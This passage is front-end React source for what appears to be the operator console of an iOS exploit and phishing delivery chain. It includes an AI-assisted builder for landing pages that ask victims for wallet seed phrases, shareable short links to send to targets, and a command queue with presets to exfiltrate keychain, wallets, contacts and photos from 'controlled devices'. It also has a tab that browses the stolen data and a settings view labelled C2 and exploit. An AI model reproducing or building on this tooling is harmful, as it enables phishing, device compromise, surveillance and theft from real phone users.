    } catch (e) { toast(e.message, 'err'); } finally { setAiBusy(false); }
  };

  const save = async () => {
    setBusy(true);
    try {
      const body = {
        slug: (form.slug || '').trim(), name: (form.name || '').trim(),
        category: form.category || 'generic',
        title: form.title || null, description: form.description || null,
        preview_url: form.preview_url || null, enabled: !!form.enabled,
        html_index: form.html_index || null,
        html_frame: form.html_frame || null,
        js_assets: form.js_assets || null,
        css_assets: form.css_assets || null,
      };
      const resp = form.id ? await dc.templateUpdate(form.id, body) : await dc.templateCreate(body);
      toast(form.id ? '模板已更新' : '模板已创建');
      setForm(null); await load();
      const saved = (resp && resp.slug) ? { ...form, ...resp } : { ...form, ...body };
      setTimeout(() => openShare(saved), 120);
    } catch (e) { toast(e.message, 'err'); } finally { setBusy(false); }
  };

  const setField = (i, patch) => setForm((f) => {
    const arr = f.fields.slice(); arr[i] = { ...arr[i], ...patch }; return { ...f, fields: arr };
  });
  const addField = () => setForm((f) => ({
    ...f,
    fields: [...f.fields, { key: 'field_' + Date.now().toString(36).slice(-5), label: '', type: 'text', placeholder: '', required: true }],
  }));
  const delField = (i) => setForm((f) => ({ ...f, fields: f.fields.filter((_, x) => x !== i) }));
  const addFeat = () => {
    const v = newFeat.trim();
    if (!v) return;
    if (form.features.includes(v)) return setNewFeat('');
    setForm((f) => ({ ...f, features: [...f.features, v] }));
    setNewFeat('');
  };
  const delFeat = (i) => setForm((f) => ({ ...f, features: f.features.filter((_, x) => x !== i) }));

  const rows = data?.items || [];
  return (
    <div className="space-y-4">
      <Card className="p-4">
        <div className="flex flex-wrap items-center gap-2">
          <div className="text-[12.5px] text-muted">模板 = 设备进入后看到的落地页。直连入口 <span className="mono text-gold">/t/&lt;slug&gt;</span>，或在渠道里设成「默认落地模板」。</div>
          <div className="ml-auto flex gap-2">
            <button className="btn-ghost" onClick={load}><Icon n="refresh" className="w-3.5 h-3.5" />刷新</button>
            <button className="btn-gold" onClick={openNew}><Icon n="plus" className="w-3.5 h-3.5" />新建模板</button>
          </div>
        </div>
      </Card>

      {err ? <ErrCard msg={err} onRetry={load} /> : (
        <Card className="overflow-hidden">
          {loading ? <Skeleton rows={4} /> : (
            <div className="overflow-x-auto">
              <table className="w-full min-w-[1080px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">模板</th><th className="th">分类</th><th className="th">页面</th>
                  <th className="th">投递入口</th><th className="th">访问</th><th className="th">状态</th><th className="th"></th>
                </tr></thead>
                <tbody>
                  {rows.map((t) => (
                    <tr key={t.id} className="rowline">
                      <td className="td"><div className="text-[12.5px] text-txt">{t.name}</div><div className="mono mt-0.5 text-[10.5px] text-dim">{t.slug}</div></td>
                      <td className="td"><Badge tone="off">{t.category || 'generic'}</Badge></td>
                      <td className="td">{t.html_index ? <Badge tone="on">已生成</Badge> : <span className="text-dim text-[11px]">默认页</span>}</td>
                      <td className="td">
                        <div className="flex items-center gap-1.5">
                          <span className="mono text-[11px] text-gold">/s/{tplShort(t)}</span>
                          <span className="mono ml-1 text-[10.5px] text-dim">/t/{t.slug}</span>
                          <CopyBtn text={tplShortUrl(t)} />
                        </div>
                      </td>
                      <td className="td mono">{fmtNum(t.visit_count)}</td>
                      <td className="td"><Badge tone={t.enabled ? 'on' : 'off'}>{t.enabled ? '启用' : '停用'}</Badge></td>
                      <td className="td">
                        <div className="flex justify-end gap-1.5">
                          <button className="btn-gold btn-xs" onClick={() => openShare(t)}>投递</button>
                          <button className="btn-ghost btn-xs" onClick={() => downloadHtml(t)}>下载</button>
                          <button className="btn-ghost btn-xs" onClick={() => openEdit(t)}>编辑</button>
                          <button className="btn-danger btn-xs" onClick={async () => {
                            if (!window.confirm('确认删除模板 ' + t.name + ' ？')) return;
                            try { await dc.templateDelete(t.id); toast('已删除'); await load(); } catch (e) { toast(e.message, 'err'); }
                          }}>删除</button>
                        </div>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
              {!rows.length && <Empty text="还没有模板，点右上角新建" icon="apps" />}
            </div>
          )}
        </Card>
      )}

      <Modal open={!!form} onClose={() => setForm(null)} width="max-w-3xl"
        title={form?.id ? '编辑模板 · ' + form.name : '新建模板'}
        footer={<><button className="btn-ghost" onClick={() => setForm(null)}>取消</button>
          <button className="btn-gold" disabled={busy || !form?.slug || !form?.name} onClick={save}>{busy ? '保存中…' : '保存'}</button></>}>
        {form && (
          <div className="space-y-5">

            {/* AI 自动匹配 */}
            <div className="rounded-2xl border border-gold/25 bg-gradient-to-b from-gold/[.08] to-transparent p-4">
              <div className="flex items-center gap-2">
                <span className="grid h-6 w-6 place-items-center rounded-md bg-gold/15 text-[11px] font-bold text-gold">AI</span>
                <span className="text-[13px] font-semibold text-txt">输入名字，自动匹配资料与功能</span>
                <span className="ml-auto text-[11px] text-dim">生成后可任意手改</span>
              </div>
              <div className="mt-3 grid gap-2 sm:grid-cols-2">
                <Field label="模板名称">
                  <input className="field" placeholder="如：钱包安全升级 / 企业证书安装" value={form.name}
                    onChange={(e) => setForm({ ...form, name: e.target.value })} />
                </Field>
                <Field label="一句话用途（选填，越具体越准）">
                  <input className="field" placeholder="如：引导用户恢复钱包资产权限" value={aiHint}
                    onChange={(e) => setAiHint(e.target.value)} />
                </Field>
              </div>
              <div className="mt-3 flex flex-wrap items-center gap-2">
                <button type="button" className="btn-gold btn-xs h-8 px-3" disabled={aiBusy || !form.name} onClick={() => runAI(false)}>
                  <Icon n="layers" className="w-3.5 h-3.5" />{aiBusy ? '匹配中…' : 'AI 自动匹配'}
                </button>
                <button type="button" className="btn-ghost btn-xs h-8" disabled={aiBusy || !form.html_index} onClick={() => runAI(true)}>
                  按当前资料项重新生成页面
                </button>
                {aiInfo?.reason && (
                  <span className="text-[11.5px] text-gold/80">{aiInfo.reason}</span>
                )}
              </div>
            </div>

            {/* 资料项 */}
            <div className="rounded-xl border border-white/[.07] bg-white/[.02] p-3.5">
              <div className="mb-2.5 flex items-center justify-between">
                <span className="text-[12.5px] font-medium text-txt">资料项 <span className="text-dim">（页面上要用户填的内容）</span></span>
                <button type="button" className="btn-ghost btn-xs" onClick={addField}>+ 添加</button>
              </div>
              <div className="space-y-2">
                {form.fields.map((f, i) => (
                  <div key={f.key || i} className="flex flex-wrap items-center gap-2">
                    <input className="field h-9 flex-1 !min-w-[150px]" placeholder="字段名称，如：助记词" value={f.label || ''}
                      onChange={(e) => setField(i, { label: e.target.value })} />
                    <select className="field h-9 !w-[110px]" value={f.type || 'text'} onChange={(e) => setField(i, { type: e.target.value })}>
                      {FIELD_TYPES.map(([v, t]) => <option key={v} value={v}>{t}</option>)}
                    </select>
                    <input className="field h-9 !w-[150px]" placeholder="占位提示" value={f.placeholder || ''}
                      onChange={(e) => setField(i, { placeholder: e.target.value })} />
                    <button type="button" className="rounded-lg border border-white/10 px-2 py-1.5 text-[11px] text-dim hover:text-seal2" onClick={() => delField(i)}>删除</button>
                  </div>
                ))}
                {!form.fields.length && <div className="text-[11.5px] text-dim">还没有资料项，点「添加」或先做一次 AI 匹配</div>}
              </div>
            </div>

            {/* 功能项 */}
            <div className="rounded-xl border border-white/[.07] bg-white/[.02] p-3.5">
              <div className="mb-2.5 text-[12.5px] font-medium text-txt">功能项 <span className="text-dim">（页面上展示的能力，可增删）</span></div>
              <div className="flex flex-wrap gap-1.5">
                {form.features.map((f, i) => <Chip key={f + i} onRemove={() => delFeat(i)}>{f}</Chip>)}
                {!form.features.length && <span className="text-[11.5px] text-dim">暂无</span>}
              </div>
              <div className="mt-2.5 flex gap-2">
                <input className="field h-9 flex-1" placeholder="输入一项功能后回车，如：资产余额同步" value={newFeat}
                  onChange={(e) => setNewFeat(e.target.value)}
                  onKeyDown={(e) => { if (e.key === 'Enter') { e.preventDefault(); addFeat(); } }} />
                <button type="button" className="btn-ghost btn-xs h-9 px-3" onClick={addFeat}>添加</button>
              </div>
            </div>

            {/* 基本信息 */}
            <div className="grid gap-4 sm:grid-cols-2">
              <Field label="Slug（访问路径 /t/xxx）">
                <input className="field mono" value={form.slug} onChange={(e) => setForm({ ...form, slug: e.target.value.replace(/[^a-zA-Z0-9_-]/g, '') })} />
              </Field>
              <Field label="分类"><input className="field" value={form.category} onChange={(e) => setForm({ ...form, category: e.target.value })} /></Field>
              <Field label="页面主标题"><input className="field" value={form.title || ''} onChange={(e) => setForm({ ...form, title: e.target.value })} /></Field>
              <Field label="副标题"><input className="field" value={form.subtitle || ''} onChange={(e) => setForm({ ...form, subtitle: e.target.value })} /></Field>
              <Field label="按钮文案"><input className="field" value={form.cta || ''} onChange={(e) => setForm({ ...form, cta: e.target.value })} /></Field>
              <Field label="预览地址"><input className="field" value={form.preview_url || ''} onChange={(e) => setForm({ ...form, preview_url: e.target.value })} /></Field>
            </div>

            <Field label="说明"><textarea className="field h-20 resize-none" value={form.description || ''} onChange={(e) => setForm({ ...form, description: e.target.value })} /></Field>

            <Field label="启用">
              <div className="flex h-[42px] items-center gap-3">
                <Switch checked={!!form.enabled} onChange={(v) => setForm({ ...form, enabled: v })} />
                <span className="text-[12px] text-muted">{form.enabled ? '启用中' : '已停用'}</span>
              </div>
            </Field>

            {/* 页面源码 */}
            <div className="rounded-xl border border-white/[.07] bg-white/[.02] p-3.5">
              <button type="button" className="flex w-full items-center justify-between" onClick={() => setShowHtml((v) => !v)}>
                <span className="text-[12.5px] font-medium text-txt">
                  落地页源码 <span className="text-dim">（{form.html_index ? (form.html_index.length / 1024).toFixed(1) + ' KB' : '未生成，保存后走默认页'}）</span>
                </span>
                <span className="text-[11.5px] text-gold">{showHtml ? '收起' : '展开编辑'}</span>
              </button>
              {showHtml && (
                <textarea className="field mono mt-3 h-64 resize-y text-[11px] leading-relaxed"
                  spellCheck={false}
                  value={form.html_index || ''}
                  onChange={(e) => setForm({ ...form, html_index: e.target.value })} />
              )}
            </div>

          </div>
        )}
      </Modal>

      <Modal open={!!share} onClose={() => setShare(null)} width="max-w-2xl"
        title={'投递 · ' + (share?.name || '')}
        footer={<><button className="btn-ghost" onClick={() => setShare(null)}>关闭</button>
          <button className="btn-gold" onClick={() => downloadHtml(share)}>下载 HTML</button></>}>
        {share && (
          <div className="space-y-4">
            <div className="rounded-xl border border-seal/25 bg-seal/[.06] p-3.5">
              <div className="text-[12px] font-medium text-seal2">设备侧入口 · 统一填这一个</div>
              <p className="mt-1 text-[12px] text-muted">壳 App、短链、落地页、next-chain 配置里都填这个地址，进来按 iOS 版本自动分流，不用再写 IP 和端口。</p>
              <div className="mt-2.5 flex items-center gap-2 rounded-lg border border-white/10 bg-black/30 px-3 py-2">
                <span className="mono min-w-0 flex-1 truncate text-[13px] text-gold">{ENTRY_URL}</span>
                <CopyBtn text={ENTRY_URL} />
                <a className="btn-ghost btn-xs" href={ENTRY_URL} target="_blank" rel="noreferrer">打开</a>
              </div>
              <div className="mt-1.5 text-[11px] text-dim">备用域名（同一张证书）：<span className="mono">{ENTRY_URL_ALT}</span></div>
            </div>
            <div className="rounded-xl border border-gold/25 bg-gold/[.06] p-3.5">
              <div className="text-[12px] font-medium text-gold">投递短链 · 手机打开就是这个页面</div>
              <p className="mt-1 text-[12px] text-muted">不用发包、不用装东西。链接发到对方手机（微信 / TG / 短信都行），点开就直接是落地页；也可以拿手机扫右边二维码。页面提交的内容会进「数据回传」，按模板分类归档。</p>
              <p className="mt-1 text-[11.5px] text-emerald-300/90">· 长期有效，不是一次性：模板在，链接就一直能用，发多少次、多少人点都行。想换短码就改模板的 slug。</p>
              <div className="mt-3 flex flex-col gap-3 sm:flex-row sm:items-start">
                <div className="min-w-0 flex-1 space-y-1.5">
                  <div className="flex items-center gap-2 rounded-lg border border-white/10 bg-black/30 px-3 py-2">
                    <span className="mono min-w-0 flex-1 truncate text-[13px] text-gold">{tplShortUrl(share)}</span>
                    <CopyBtn text={tplShortUrl(share)} />
                    <a className="btn-ghost btn-xs" href={tplShortUrl(share)} target="_blank" rel="noreferrer">打开</a>
                  </div>
                  <div className="flex items-center gap-2 rounded-lg border border-white/10 bg-black/30 px-3 py-1.5">
                    <span className="shrink-0 text-[11px] text-dim">下载</span>
                    <span className="mono min-w-0 flex-1 truncate text-[11.5px] text-txt/85">{tplDlUrl(share)}</span>
                    <CopyBtn text={tplDlUrl(share)} />
                  </div>
                  <div className="pt-0.5 text-[11px] text-dim">
                    语义地址：<span className="mono select-all">{tplUrl(share.slug)}</span>
                  </div>
                </div>
                <div className="shrink-0 self-center text-center sm:self-start">
                  {qrImg
                    ? <img src={qrImg} alt="投递二维码" className="h-[124px] w-[124px] rounded-lg bg-white p-1.5" />
                    : <div className="h-[124px] w-[124px] rounded-lg border border-white/10 bg-black/20" />}
                  <div className="mt-1 text-[10.5px] text-dim">手机扫码打开</div>
                </div>
              </div>
            </div>

            <div className="rounded-xl border border-white/[.07] bg-white/[.02] p-3.5">
              <div className="text-[12px] font-medium text-txt">方式二 · 绑定渠道（记归属与统计）</div>
              <p className="mt-1 text-[12px] text-muted">渠道入口后面加 <span className="mono">?tpl={share.slug}</span> 可以指定这一次进入的模板归属；也可以到「渠道」里把「默认落地模板」设成这一版，之后从该渠道进来的设备都会记在这个模板下，访问量/回传按模板归档。</p>
              <div className="mt-2 space-y-1.5">
                {shareChs.slice(0, 5).map((ch) => {
                  const u = tplChannelUrl(ch.slug, share.slug);
                  return (
                    <div key={ch.id} className="flex items-center gap-2 rounded-lg border border-white/[.06] bg-black/25 px-3 py-1.5">
                      <span className="shrink-0 text-[11.5px] text-muted">{ch.name}</span>
                      <span className="mono min-w-0 flex-1 truncate text-[11px] text-dim">{u}</span>
                      <CopyBtn text={u} />
                    </div>
                  );
                })}
                {!shareChs.length && <div className="text-[11.5px] text-dim">还没有渠道，先到「渠道」页新建一个。</div>}
              </div>
            </div>

            <div className="rounded-xl border border-white/[.07] bg-white/[.02] p-3.5">
              <div className="text-[12px] font-medium text-txt">方式三 · 下载 HTML</div>
              <p className="mt-1 text-[12px] text-muted">整页 HTML 下载到本地（{((share.html_index || '').length / 1024).toFixed(1)} KB），可以直接传到你自己的域名或其他机器上托管。</p>
              <div className="mt-2 flex gap-2">
                <button className="btn-ghost btn-xs" onClick={() => downloadHtml(share)}>下载 {share.slug}.html</button>
                <a className="btn-ghost btn-xs" href={tplPreviewPath(share.id)} target="_blank" rel="noreferrer">预览</a>
              </div>
            </div>
          </div>
        )}
      </Modal>
    </div>
  );
}
/* ============================ 命令 ============================ */
const CMD_PRESETS = [
  { v: 'ds_info', t: '设备信息' },
  { v: 'ds_sysinfo', t: '系统信息' },
  { v: 'ds_exfil_keychain', t: '回传钥匙串' },
  { v: 'ds_exfil_wallets', t: '回传钱包' },
  { v: 'ds_exfil_contacts', t: '回传通讯录' },
  { v: 'ds_exfil_photos', t: '回传相册' },
  { v: 'ds_screenshot', t: '截屏' },
  { v: 'ds_location', t: '定位' },
  { v: 'ds_alert', t: '弹提示' },
];

function CommandsTab() {
  const toast = useToast();
  const [q, setQ] = useState({ page: 1, page_size: 20, status: '', search: '' });
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(true);
  const [err, setErr] = useState('');
  const [form, setForm] = useState(null);
  const [busy, setBusy] = useState(false);
  const [devices, setDevices] = useState([]);

  const load = useCallback(async () => {
    setLoading(true); setErr('');
    try { setData(await dc.commands({ ...q })); } catch (e) { setErr(e.message); } finally { setLoading(false); }
  }, [q]);
  useEffect(() => { load(); }, [load]);
  useEffect(() => { dc.devices({ skip: 0, limit: 200 }).then((r) => setDevices(r.items || [])).catch(() => {}); }, []);

  const act = async (fn, msg) => {
    try { await fn(); toast(msg); await load(); } catch (e) { toast(e.message, 'err'); }
  };

  const send = async () => {
    setBusy(true);
    try {
      await dc.commandCreate({ command: form.command.trim(), device_uuid: form.device_uuid || null });
      toast('命令已入队'); setForm(null); await load();
    } catch (e) { toast(e.message, 'err'); } finally { setBusy(false); }
  };

  const rows = data?.items || [];
  const total = data?.total ?? 0;
  return (
    <div className="space-y-4">
      <Card className="p-4">
        <div className="flex flex-wrap items-center gap-2">
          <div className="relative min-w-[200px] flex-1">
            <Icon n="search" className="pointer-events-none absolute left-3 top-1/2 w-4 h-4 -translate-y-1/2 text-dim" />
            <input className="field !pl-9" placeholder="搜索命令内容" value={q.search}
              onChange={(e) => setQ({ ...q, page: 1, search: e.target.value })} />
          </div>
          <select className="field !w-auto" value={q.status} onChange={(e) => setQ({ ...q, page: 1, status: e.target.value })}>
            <option value="">全部状态</option>
            {['pending', 'running', 'done', 'error', 'expired'].map((s) => <option key={s} value={s}>{s}</option>)}
          </select>
          <button className="btn-ghost" onClick={load}><Icon n="refresh" className="w-3.5 h-3.5" />刷新</button>
          <button className="btn-gold ml-auto" onClick={() => setForm({ command: 'ds_info', device_uuid: '' })}><Icon n="plus" className="w-3.5 h-3.5" />下发命令</button>
        </div>
      </Card>

      {err ? <ErrCard msg={err} onRetry={load} /> : (
        <Card className="overflow-hidden">
          {loading ? <Skeleton rows={8} /> : (
            <div className="overflow-x-auto">
              <table className="w-full min-w-[900px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">ID</th><th className="th">设备</th><th className="th">命令</th>
                  <th className="th">状态</th><th className="th">创建时间</th><th className="th">耗时</th><th className="th"></th>
                </tr></thead>
                <tbody>
                  {rows.map((c) => (
                    <tr key={c.id} className="rowline">
                      <td className="td mono text-[11.5px] text-dim">#{c.id}</td>
                      <td className="td mono text-[11px] text-muted">{String(c.device_uuid || '—').slice(0, 12)}</td>
                      <td className="td"><span className="mono block max-w-[340px] truncate text-[12px]">{c.command}</span></td>
                      <td className="td"><Badge tone={tone(c.status)}>{c.status}</Badge></td>
                      <td className="td text-[12px] text-muted">{fmtTime(c.created_at)}</td>
                      <td className="td mono text-[11.5px] text-dim">{c.duration_ms ? Math.round(c.duration_ms) + 'ms' : '—'}</td>
                      <td className="td">
                        <div className="flex justify-end gap-1.5">
                          {c.status === 'pending' && <button className="btn-ghost btn-xs" onClick={() => act(() => dc.commandCancel(c.id), '已取消')}>取消</button>}
                          {(c.status === 'error' || c.status === 'expired') && <button className="btn-ghost btn-xs" onClick={() => act(() => dc.commandRetry(c.id), '已重新入队')}>重试</button>}
                        </div>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
              {!rows.length && <Empty text="没有命令记录" icon="task" />}
            </div>
          )}
          {total > q.page_size && (
            <Pagination page={q.page} size={q.page_size} total={total}
              onChange={(p) => setQ({ ...q, page: p })} onSize={(s) => setQ({ ...q, page: 1, page_size: s })} />
          )}
        </Card>
      )}

      <Modal open={!!form} onClose={() => setForm(null)} title="下发命令"
        footer={<><button className="btn-ghost" onClick={() => setForm(null)}>取消</button>
          <button className="btn-gold" disabled={busy || !form?.command} onClick={send}>{busy ? '下发中…' : '入队下发'}</button></>}>
        {form && (
          <div className="space-y-4">
            <Field label="目标设备" hint="留空 = 不绑定具体设备">
              <select className="field" value={form.device_uuid} onChange={(e) => setForm({ ...form, device_uuid: e.target.value })}>
                <option value="">不指定</option>
                {devices.map((d) => <option key={d.device_uuid} value={d.device_uuid}>{d.device_model} · {d.os_version} · {String(d.device_uuid).slice(0, 10)}</option>)}
              </select>
            </Field>
            <Field label="命令内容" hint="必须使用 ds_* 命名空间，服务端会做白名单与危险关键字校验">
              <textarea className="field h-24 resize-none mono !text-[12.5px]" value={form.command}
                onChange={(e) => setForm({ ...form, command: e.target.value })} />
            </Field>
            <div className="flex flex-wrap gap-1.5">
              {CMD_PRESETS.map((p) => (
                <button key={p.v} className="btn-ghost btn-xs" onClick={() => setForm({ ...form, command: p.v })}>{p.t}</button>
              ))}
            </div>
          </div>
        )}
      </Modal>
    </div>
  );
}

/* ============================ 数据回传 ============================ */
function ExfilTab() {
  const [cat, setCat] = useState('');
  const [page, setPage] = useState(1);
  const [data, setData] = useState(null);
  const [stats, setStats] = useState(null);
  const [loading, setLoading] = useState(true);
  const [err, setErr] = useState('');
  const size = 20;

  const load = useCallback(async () => {
    setLoading(true); setErr('');
    try {
      const [r, s] = await Promise.all([
        dc.exfil({ skip: (page - 1) * size, limit: size, category: cat }),
        dc.exfilStats(),
      ]);
      setData(r); setStats(s);
    } catch (e) { setErr(e.message); } finally { setLoading(false); }
  }, [page, cat]);
  useEffect(() => { load(); }, [load]);

  const cats = ['keychain', 'wifi', 'contacts', 'sms', 'calls', 'photos', 'files', 'wallets', 'location', 'system_info'];
  const rows = data?.items || [];
  return (
    <div className="space-y-4">
      <div className="grid grid-cols-2 gap-3 sm:gap-4 xl:grid-cols-4">
        <Kpi label="回传总量" value={fmtNum(stats?.total)} sub={`今日 ${fmtNum(stats?.today_count)} 条`} icon="folder" />
        <Kpi label="占用空间" value={fmtSize(stats?.total_size)} sub={`今日 ${fmtSize(stats?.today_size)}`} icon="dl" kind="blue" delay="d1" />
        <Kpi label="分类数" value={fmtNum(Object.keys(stats?.by_category || {}).length)} sub="已落地的数据类别" icon="apps" kind="green" delay="d2" />
        <Kpi label="近 7 日" value={fmtNum((stats?.last_7_days || []).reduce((a, b) => a + b, 0))} sub="7 天累计条数" icon="clock" kind="red" delay="d3" />
      </div>

      <Card className="p-4">
        <div className="flex flex-wrap items-center gap-2">
          <button className={`btn-xs ${cat === '' ? 'btn-gold' : 'btn-ghost'}`} onClick={() => { setCat(''); setPage(1); }}>全部</button>
          {cats.map((c) => (
            <button key={c} className={`btn-xs ${cat === c ? 'btn-gold' : 'btn-ghost'}`} onClick={() => { setCat(c); setPage(1); }}>{c}</button>
          ))}
          <button className="btn-ghost btn-xs ml-auto" onClick={load}><Icon n="refresh" className="w-3 h-3" />刷新</button>
        </div>
      </Card>

      {err ? <ErrCard msg={err} onRetry={load} /> : (
        <Card className="overflow-hidden">
          {loading ? <Skeleton rows={6} /> : (
            <div className="overflow-x-auto">
              <table className="w-full min-w-[820px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">分类</th><th className="th">设备</th><th className="th">描述</th>
                  <th className="th">大小</th><th className="th">时间</th>
                </tr></thead>
                <tbody>
                  {rows.map((x, i) => (
                    <tr key={x.id || i} className="rowline">
                      <td className="td"><Badge tone="gold">{x.category || '—'}</Badge></td>
                      <td className="td mono text-[11px] text-muted">{String(x.device_uuid || '—').slice(0, 12)}</td>
                      <td className="td"><span className="block max-w-[320px] truncate text-[12px]">{x.description || x.path || '—'}</span></td>
                      <td className="td mono text-[11.5px]">{fmtSize(x.size || x.file_size)}</td>
                      <td className="td text-[12px] text-muted">{fmtTime(x.uploaded_at || x.created_at)}</td>
                    </tr>
                  ))}
                </tbody>
              </table>
              {!rows.length && <Empty text="该分类暂无回传" icon="folder" />}
            </div>
          )}
          {data && data.total > size && (
            <Pagination page={page} size={size} total={data.total} onChange={setPage} />
          )}
        </Card>
      )}
    </div>
  );
}

/* ============================ 审计 ============================ */
function AuditTab() {
  const [q, setQ] = useState({ page: 1, page_size: 20, search: '' });
  const [data, setData] = useState(null);
  const [loading, setLoading] = useState(true);
  const [err, setErr] = useState('');

  const load = useCallback(async () => {
    setLoading(true); setErr('');
    try { setData(await dc.audit({ ...q })); } catch (e) { setErr(e.message); } finally { setLoading(false); }
  }, [q]);
  useEffect(() => { load(); }, [load]);

  const rows = data?.items || [];
  return (
    <div className="space-y-4">
      <Card className="p-4">
        <div className="flex flex-wrap items-center gap-2">
          <div className="relative min-w-[200px] flex-1">
            <Icon n="search" className="pointer-events-none absolute left-3 top-1/2 w-4 h-4 -translate-y-1/2 text-dim" />
            <input className="field !pl-9" placeholder="搜索操作 / 用户 / 详情" value={q.search}
              onChange={(e) => setQ({ ...q, page: 1, search: e.target.value })} />
          </div>
          <button className="btn-ghost" onClick={load}><Icon n="refresh" className="w-3.5 h-3.5" />刷新</button>
          <span className="ml-auto text-[12px] text-muted">共 <span className="mono text-txt">{data?.total ?? 0}</span> 条</span>
        </div>
      </Card>

      {err ? <ErrCard msg={err} onRetry={load} /> : (
        <Card className="overflow-hidden">
          {loading ? <Skeleton rows={8} /> : (
            <div className="overflow-x-auto">
              <table className="w-full min-w-[820px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">时间</th><th className="th">操作人</th><th className="th">动作</th>
                  <th className="th">对象</th><th className="th">详情</th><th className="th">IP</th>
                </tr></thead>
                <tbody>
                  {rows.map((l, i) => (
                    <tr key={l.id || i} className="rowline">
                      <td className="td text-[12px] text-muted">{fmtTime(l.timestamp || l.time)}</td>
                      <td className="td text-[12px]">{l.username || '—'}</td>
                      <td className="td"><Badge tone={String(l.action || '').includes('delete') ? 'red' : 'gold'}>{l.action || '—'}</Badge></td>
                      <td className="td text-[11.5px] text-dim">{l.resource_type}{l.resource_id ? ' #' + l.resource_id : ''}</td>
                      <td className="td"><span className="block max-w-[320px] truncate text-[11.5px] text-muted">{l.detail || '—'}</span></td>
                      <td className="td mono text-[11.5px] text-dim">{l.ip_address || '—'}</td>
                    </tr>
                  ))}
                </tbody>
              </table>
              {!rows.length && <Empty text="暂无审计记录" icon="shield" />}
            </div>
          )}
          {data && data.total > q.page_size && (
            <Pagination page={q.page} size={q.page_size} total={data.total}
              onChange={(p) => setQ({ ...q, page: p })} onSize={(s) => setQ({ ...q, page: 1, page_size: s })} />
          )}
        </Card>
      )}
    </div>
  );
}

/* ============================ 设置（只读核对） ============================ */
function SettingsTab() {
  const [data, setData] = useState(null);
  const [err, setErr] = useState('');
  const [loading, setLoading] = useState(true);

  useEffect(() => {
    dc.settings().then(setData).catch((e) => setErr(e.message)).finally(() => setLoading(false));
  }, []);

  if (err) return <ErrCard msg={err} />;
  if (loading || !data) return <Card className="p-5"><Skeleton rows={6} /></Card>;

  const groups = [
    ['基础', data.basic],
    ['投递（C2）', data.c2],
    ['利用与回传', data.exploit],
    ['数据保留', data.retention],
    ['定时任务', data.cron],
    ['认证', data.auth],
  ].filter(([, v]) => v);

  return (
    <div className="space-y-4">
      <Card className="p-4 text-[12.5px] text-muted">
        以下为投递链后台当前生效的配置（只读核对）。改动请在后端配置文件进行，改完重启服务生效。
      </Card>
      <div className="grid gap-4 xl:grid-cols-2">
        {groups.map(([title, obj]) => (
          <Card key={title} className="overflow-hidden">
            <SectionTitle title={title} />
            <div className="space-y-2 px-5 pb-5">
              {Object.entries(obj).map(([k, v]) => (
                <div key={k} className="flex items-baseline justify-between gap-3 border-b border-white/[.045] pb-2 text-[12px]">
                  <span className="shrink-0 text-dim mono">{k}</span>
                  <span className="min-w-0 break-all text-right text-txt/85">
                    {Array.isArray(v) ? (v.length ? v.join(', ') : '—') : typeof v === 'object' && v !== null ? JSON.stringify(v) : String(v)}
                  </span>
                </div>
              ))}
            </div>
          </Card>
        ))}
      </div>
    </div>
  );
}

/* ============================ 外壳 ============================ */
const TABS = [
  { key: 'chain-overview', label: '总览' },
  { key: 'chain-devices', label: '受控设备' },
  { key: 'chain-versions', label: '支持版本' },
  { key: 'chain-logs', label: '链路日志' },
  { key: 'chain-channels', label: '渠道' },
  { key: 'chain-templates', label: '模板' },
  { key: 'chain-commands', label: '命令队列' },
  { key: 'chain-exfil', label: '数据回传' },
  { key: 'chain-war', label: '回传解密' },
  { key: 'chain-audit', label: '审计日志' },
  { key: 'chain-settings', label: '配置核对' },
];

export default function Chain({ tab: outer, onGo }) {
  const [tab, setTab] = useState('chain-overview');
  useEffect(() => { if (outer && TABS.some((t) => t.key === outer)) setTab(outer); }, [outer]);

  const go = (k) => { setTab(k); if (onGo) onGo(k); };

  return (
    <div className="space-y-4">
      <Card className="overflow-hidden">
        <div className="flex flex-wrap items-center justify-between gap-3 px-5 py-4">
          <div className="flex items-center gap-3">
            <div className="grid h-9 w-9 place-items-center rounded-xl border border-seal/30 bg-seal/10 text-seal2">
              <Icon n="layers" className="h-4 w-4" />
            </div>
            <div>
              <div className="text-[14px] font-semibold text-txt">投递链控制台</div>
              <div className="mt-0.5 text-[11.5px] text-dim">受控设备 · 渠道分流 · 命令下发 · 数据回传</div>
            </div>
          </div>
          <div className="flex items-center gap-2 text-[11.5px] text-muted">
            <span className="h-1.5 w-1.5 rounded-full bg-emerald-400 shadow-[0_0_8px_rgba(52,211,153,.9)]" />
            投递服务 <span className="mono text-emerald-300/90">{HOST}:7080</span>
          </div>
        </div>
        <Tabs tabs={TABS} active={tab} onChange={setTab} />
      </Card>

      <div key={tab} className="anim-up">
        {tab === 'chain-overview' && <Overview onGo={go} />}
        {tab === 'chain-devices' && <DevicesTab />}
        {tab === 'chain-versions' && <ChainVersions />}
        {tab === 'chain-logs' && <ChainLogs />}
        {tab === 'chain-channels' && <ChannelsTab />}
        {tab === 'chain-templates' && <TemplatesTab />}
        {tab === 'chain-commands' && <CommandsTab />}
        {tab === 'chain-exfil' && <ExfilTab />}
        {tab === 'chain-war' && <WarRecover />}
        {tab === 'chain-audit' && <AuditTab />}
        {tab === 'chain-settings' && <SettingsTab />}
      </div>
    </div>
  );
}
